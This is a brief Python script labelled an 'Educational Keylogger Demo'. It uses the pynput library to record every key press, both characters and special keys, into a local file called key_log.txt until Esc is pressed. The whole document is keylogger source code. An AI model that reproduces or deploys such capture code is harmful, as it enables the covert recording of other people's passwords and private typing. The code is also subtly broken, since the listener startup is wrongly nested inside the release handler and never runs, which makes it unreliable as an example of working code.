#Educational Keylogger Demo
from pynput import keyboard
#file where keystroke will be logged
log_file = "key_log.txt"

def on_press(key):
    try:
        with open(log_file,"a") as f: 
            f.write(f"{key.char}") #record character keys
    except AttributeError:
        with open(log_file,"a") as f:
            f.write(f"[{key}]") #record special keys (like enter,shift,ctrl,etc)
            
def on_release(key):
    if key == keyboard.Key.esc: #stop logging when ESC is pressed
        return False 
    
    #start listening to keyboard
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()          